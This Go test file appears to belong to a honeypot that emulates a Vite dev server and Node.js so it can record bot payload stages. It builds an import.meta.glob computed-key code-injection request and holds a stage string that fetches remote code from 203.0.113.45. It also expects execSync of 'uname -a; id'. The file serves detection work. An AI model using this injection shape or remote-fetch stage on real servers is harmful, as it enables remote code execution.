package vite

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// The grammar of payload stages: ?: and the logical operators run only the side JavaScript runs
// (nope is not defined: running it throws); == != === !== as in Node; if and else, try, catch,
// finally and throw; function expressions and arrow functions with rest parameters, spread
// arguments, arguments and closures; .bind; a function declaration.
func TestStageGrammar(t *testing.T) {
	h := newLab(t)
	g := newGlobals(&State{}, MaxGlobalCost)
	for _, c := range []struct{ body, want string }{
		{`return 1 ? "a" : "b"`, "a"},
		{`return 0 ? "a" : "b"`, "b"},
		{`return "" ? 1 : null ? 2 : 3`, "3"},
		{`return 1 ? 0 ? "x" : "y" : "z"`, "y"},
		{`return 0 ? nope() : 1 ? "t" : nope()`, "t"},
		{`return 1 || nope()`, "1"},
		{`return 0 && nope()`, "0"},
		{`return 0 ?? nope()`, "0"},
		{`return null ?? "n"`, "n"},
		{`return 0 || 1 && 2`, "2"},
		{`return 1 && 0 || "r"`, "r"},
		{`return 1 || nope() ? "c" : nope()`, "c"},
		{`return 0 && nope() === nope() || "e"`, "e"},
		{`return [1 == "1", 1 === "1", null == undefined, null === undefined, null == 0, "" == 0, true == 1, "1" != 1, NaN == NaN, [1] == 1, [] == "", 2 !== 2, 1 + 1 == 2].join()`,
			"true,false,true,false,false,true,true,false,false,true,true,false,true"},
		{`var p = globalThis.process; return [p === globalThis.process, globalThis === global, p.getBuiltinModule === p.getBuiltinModule, ({}) === ({})].join()`, "true,true,true,false"},
		{`globalThis._eq = []; var a = _eq; return [a === _eq, _eq === _eq, a == _eq].join()`, "true,true,true"},
		{`var r = "a"; if (r === "a") r += "1"; else r += "2"; if (!r) { r = nope() } else if (r == "a1") { r += "!" } else { nope() } return r`, "a1!"},
		{"if (0) nope()\nreturn \"n\"", "n"},
		{`if (1) return "t"; return "f"`, "t"},
		{`if (0) { if (1) { nope() } } else return "e"`, "e"},
		{`try { null.x } catch (e) { return String(e) + "|" + e.message + "|" + e.name }`,
			"TypeError: Cannot read properties of null (reading 'x')|Cannot read properties of null (reading 'x')|TypeError"},
		{`try { throw "x" } catch (e) { return e + "!" }`, "x!"},
		{`try { var l = 1 } catch { return "no" } return "yes" + l`, "yes1"},
		{`try { return "a" } finally { globalThis._fin = "f" }`, "a"},
		{`return _fin`, "f"},
		{`var e = "outer"; try { throw 1 } catch (e) { } return e`, "outer"},
		{`try { try { throw "in" } finally { globalThis._fin2 = 1 } } catch (e) { return e + _fin2 }`, "in1"},
		{`var f = function (a, ...r) { return a + r.length + arguments.length }; return f(1, 2, 3)`, "6"},
		{`var f = function (a, b) { return a + b }; var x = [1, 2]; return "" + f(...x) + f(1)`, "3NaN"},
		{`var g = (a, b) => a * b; var h = x => { return x + 1 }; return g(2, 3) + h(1)`, "8"},
		{`return (() => "z")() + ((...r) => r.join("-"))(1, 2)`, "z1-2"},
		{`var k = 5; var f = () => k; k = 6; return f()`, "6"},
		{`var n = 0; var inc = () => { n += 1 }; inc(); inc(); return n`, "2"},
		{`return (function () { return (() => arguments[0])() })("q")`, "q"},
		{`var p = globalThis.process; var m = p.getBuiltinModule.bind(p); return m("os").hostname()`, "vm"},
		{`var f = function (a, b) { return a + b }; return f.bind(null, "x")("y")`, "xy"},
		{`function sq(n) { return n * n } return sq(4)`, "16"},
		{`return typeof (x => x) + typeof function () {}`, "functionfunction"},
		{`return typeof require + typeof module + typeof exports`, "undefinedundefinedundefined"}, // a Function body has no require
		{`var o = process.getBuiltinModule("os"); try { o.nope() } catch (e) { return e.message }`, "o.nope is not a function"},
		{`var q = {}; try { q.x.y() } catch (e) { return e.message }`, "Cannot read properties of undefined (reading 'y')"},
		{`var q = {}; try { q.x() } catch (e) { return String(e) }`, "TypeError: q.x is not a function"},
	} {
		if got, _, err := runBody(h, g, c.body); err != nil || got != c.want {
			t.Errorf("%s: %q %v, want %q", c.body, got, err, c.want)
		}
	}
	for _, body := range []string{
		`var f = function () { return f() }; return f()`,  // the bound on calls one in another
		`try { eval("1") } catch (e) { return "caught" }`, // catch takes no construct the reader does not follow
		`try { process.exit() } catch (e) { return "caught" }`,
		`throw "x"`, `if (1) nope()`, `return 1 ? nope() : 2`, `return 0 || nope()`, `return 1 ? 2`,
		`var f = function ({a}) { return a }`, `var f = (a = 1) => a`, `try { }`, `return (a, b`,
		// a syntax error the reader's parser finds is its own (Node parsed the body whole): no catch
		`try { if (1 < 2) { } } catch (e) { return "c" }`,
		`try { return f(1 > 0) } catch (e) { return "c" }`,
		// a function of Node's that the reader does not have: not followed, not caught
		`try { process.getBuiltinModule("https").get("https://example.com/x") } catch (e) { return "E:" + e }`,
		`try { process.on("uncaughtException", 1) } catch (e) { return "c" }`,
		`try { process.getBuiltinModule("os").cpus() } catch (e) { return "c" }`,
		`try { return typeof setTimeout } catch (e) { return "c" }`, // a global Node has that the reader does not follow
	} {
		if got, _, err := runBody(h, g, body); err == nil {
			t.Errorf("%s: %q, want an error", body, got)
		}
	}
}

// JSON.stringify and an array's String stop at maxDecoded, and each array they walk is a step: an
// array that holds one array many times ends at once, not after an exponential walk.
func TestJoinBounds(t *testing.T) {
	h := newLab(t)
	big := `var s = "a"` + strings.Repeat("; s += s", 19) + "; " // 512 KiB
	nest := `var a = ["x", "y"]` + strings.Repeat("; a = [a, a]", 40) + "; "
	for _, c := range []struct {
		body string
		ok   bool
	}{
		{big + `return [s, s].join("").length`, true}, // 1 MiB
		{big + `return [s, s, s].join("").length`, false},
		{big + `return [s, s, s].toString().length`, false},
		{big + `return ("" + [s, s, s]).length`, false},
		{big + `return JSON.stringify([s]).length`, true},
		{big + `return JSON.stringify([s, s]).length`, false},
		{big + `return JSON.stringify({a: s, b: [s]}).length`, false},
		{nest + `return "" + a`, false},
		{nest + `return JSON.stringify(a)`, false},
		{nest + `return a.join("-")`, false},
	} {
		done := make(chan error, 1)
		go func() {
			_, _, err := runBody(h, newGlobals(&State{}, MaxGlobalCost), c.body)
			done <- err
		}()
		select {
		case err := <-done:
			if (err == nil) != c.ok {
				t.Errorf("%.40s ... %s: %v", c.body, c.body[strings.LastIndex(c.body, ";")+1:], err)
			}
		case <-time.After(10 * time.Second):
			t.Fatalf("%.40s ... %s: no end", c.body, c.body[strings.LastIndex(c.body, ";")+1:])
		}
	}
}

// Chunks joins the global arrays of strings, in name order; an array with a hole or a value that
// is not a string is not joined.
func TestChunks(t *testing.T) {
	str := func(s string) Global { return Global{Kind: "string", Val: s} }
	st := State{Globals: map[string]*Global{
		"_pc":  {Kind: "array", Elem: []Global{str("ab"), str("cd")}},
		"_a":   {Kind: "array", Elem: []Global{str("x")}},
		"hole": {Kind: "array", Elem: []Global{str("ab"), {Kind: "undefined"}, str("cd")}},
		"num":  {Kind: "array", Elem: []Global{str("ab"), {Kind: "number", Val: "1"}}},
		"s":    {Kind: "string", Val: "abcd"},
		"none": {Kind: "array"},
	}}
	if got := Chunks(st); !slices.Equal(got, []string{"x", "abcd"}) {
		t.Errorf("Chunks: %q", got)
	}
}

// deflated is b compressed as kind: raw, zlib or gzip.
func deflated(t *testing.T, kind string, b []byte) []byte {
	t.Helper()
	var out bytes.Buffer
	var w interface {
		Write([]byte) (int, error)
		Close() error
	}
	switch kind {
	case "zlib":
		w = zlib.NewWriter(&out)
	case "gzip":
		w = gzip.NewWriter(&out)
	default:
		w, _ = flate.NewWriter(&out, flate.BestCompression)
	}
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// zlib's sync calls inflate and gunzip as Node does, with Node's errors; the text is recorded
// (zlib.*, not a command); more than maxDecoded out is unsupported and keeps what came first.
func TestZlib(t *testing.T) {
	h := newLab(t)
	text := "require('https').get('http://203.0.113.45/s2.js')"
	b64 := func(kind string) string { return base64.StdEncoding.EncodeToString(deflated(t, kind, []byte(text))) }
	z := `process.getBuiltinModule("zlib")`
	for _, c := range []struct{ call, kind string }{
		{"inflateRawSync", "raw"}, {"inflateSync", "zlib"}, {"gunzipSync", "gzip"},
		{"unzipSync", "zlib"}, {"unzipSync", "gzip"},
	} {
		ev := &evaluator{h: h, sink: "glob"}
		v, err := ev.evalOptions("{[Function`return " + z + "." + c.call + `(Buffer.from("` + b64(c.kind) + `", "base64")).toString()` + "```]: 1}")
		keys, _ := enumerate(v)
		if err != nil || len(keys) != 1 || keys[0] != text {
			t.Errorf("%s(%s): %q %v", c.call, c.kind, keys, err)
		}
		if len(ev.calls) != 1 || ev.calls[0].API != "zlib."+c.call || ev.calls[0].Arg != text || ev.calls[0].Exit != 0 {
			t.Errorf("%s(%s): calls %+v", c.call, c.kind, ev.calls)
		}
	}
	zz := base64.StdEncoding.EncodeToString(deflated(t, "zlib", []byte(text)))
	sum := deflated(t, "zlib", []byte(text))
	sum[len(sum)-1] ^= 1 // in the Adler-32 at the end
	bad := base64.StdEncoding.EncodeToString(sum)
	for _, c := range []struct{ expr, want string }{
		{z + `.inflateSync(` + z + `.deflateSync("abc")).toString()`, "abc"},
		{z + `.inflateRawSync(` + z + `.deflateRawSync(Buffer.from("abc"))).toString()`, "abc"},
		{z + `.gunzipSync(` + z + `.gzipSync("abc")).toString()`, "abc"},
		{z + `.unzipSync(` + z + `.gzipSync("abc")).toString()`, "abc"},
		{`(() => { try { ` + z + `.inflateSync(Buffer.from("not zlib")) } catch (e) { return e.message } })()`, "incorrect header check"},
		{`(() => { try { ` + z + `.gunzipSync(Buffer.from("` + zz + `", "base64")) } catch (e) { return e.message } })()`, "incorrect header check"},
		{`(() => { try { return ` + z + `.unzipSync(` + z + `.deflateRawSync("x")) } catch (e) { return e.message } })()`, "incorrect header check"}, // unzip reads gzip or zlib only
		{`(() => { try { ` + z + `.inflateSync(Buffer.from("` + bad + `", "base64")) } catch (e) { return e.message } })()`, "incorrect data check"},
		{`(() => { try { ` + z + `.inflateRawSync(Buffer.from("` + b64("raw")[:12] + `", "base64")) } catch (e) { return String(e) } })()`, "Error: unexpected end of file"},
		{`(() => { try { ` + z + `.inflateRawSync(1) } catch (e) { return e.code } })()`, "ERR_INVALID_ARG_TYPE"},
	} {
		if got, err := evalKey(t, h, c.expr, true); err != nil || got != c.want {
			t.Errorf("%s: %q %v, want %q", c.expr, got, err, c.want)
		}
	}
	// a bomb: 2 MiB from 2 KiB is past maxDecoded, unsupported; the call keeps its start and the hash
	bomb := base64.StdEncoding.EncodeToString(deflated(t, "raw", bytes.Repeat([]byte("A"), 2<<20)))
	ev := &evaluator{h: h, sink: "glob"}
	_, err := ev.evalOptions("{[Function`return " + z + `.inflateRawSync(Buffer.from("` + bomb + `", "base64")).length` + "```]: 1}")
	if e, ok := err.(*jsErr); !ok || !e.unsupported {
		t.Errorf("bomb: %v", err)
	}
	if len(ev.calls) != 1 || ev.calls[0].Exit != 1 || len(ev.calls[0].Arg) != MaxGlobalBytes || ev.calls[0].Sum == "" {
		t.Errorf("bomb: %d calls", len(ev.calls))
	}
}

// stage reads a made-up stage of testdata/stages-doc.
func stage(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", "stages-doc", name))
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(b))
}

// stageURI is a bot's request in the shape of 2026-12-24: a glob option's computed key whose
// toString is a Function that decodes stage 1 (base64url) and calls it with args.
func stageURI(s1 string, args ...string) string {
	call := ""
	for i, a := range args {
		if i > 0 {
			call += ","
		}
		call += `"` + a + `"`
	}
	return breakout("import.meta.glob(\"/*\",{[{toString:Function`return Function(globalThis.Buffer.from(\"" +
		base64.RawURLEncoding.EncodeToString([]byte(s1)) + "\",\"base64url\").toString())(" + call + ")`}]:1})")
}

// Stages in the shapes of the bots of 2026-12-24 (testdata/stages-doc, documentation values): a
// stage 1 that finds a require and runs a command gets its ack; a stage 1 that inflates its
// argument runs a stage 2 the reader follows, and records the text of one it does not follow.
func TestPayloadStages(t *testing.T) {
	h := newLab(t)
	var st State
	r := get(h, &st, stageURI(stage(t, "exec-stage1.js")))
	want := "Host os: linux | Node: v22.23.5\n" + h.cmds["uname -a; id"].Stdout
	if r.Status != 500 || message(r) != rce(want) || r.Class != "command" {
		t.Errorf("exec stage: %d %q %s", r.Status, message(r), r.Class)
	}
	if !slices.ContainsFunc(r.Calls, func(c Call) bool { return c.API == "child_process.execSync" && c.Arg == "uname -a; id" }) {
		t.Errorf("exec stage: calls %+v", r.Calls)
	}
	s1 := stage(t, "inflate-stage1.js")
	for _, c := range []struct{ s2, want string }{
		{stage(t, "ack-stage2.js"), rce("stage two linux vm (caught)")},
		{stage(t, "loop-stage2.js"), notStatic},
	} {
		st = State{}
		r = get(h, &st, stageURI(s1, base64.RawURLEncoding.EncodeToString(deflated(t, "raw", []byte(c.s2)))))
		if r.Status != 500 || message(r) != c.want || r.Class != "exploit" {
			t.Errorf("%.30s: %d %q %s", c.s2, r.Status, message(r), r.Class)
		}
		has := func(api, arg string) bool {
			return slices.ContainsFunc(r.Calls, func(k Call) bool { return k.API == api && k.Arg == arg })
		}
		if !has("Function", s1) || !has("zlib.inflateRawSync", c.s2) || !has("Function", c.s2) {
			t.Errorf("%.30s: calls %+v", c.s2, r.Calls)
		}
	}
}
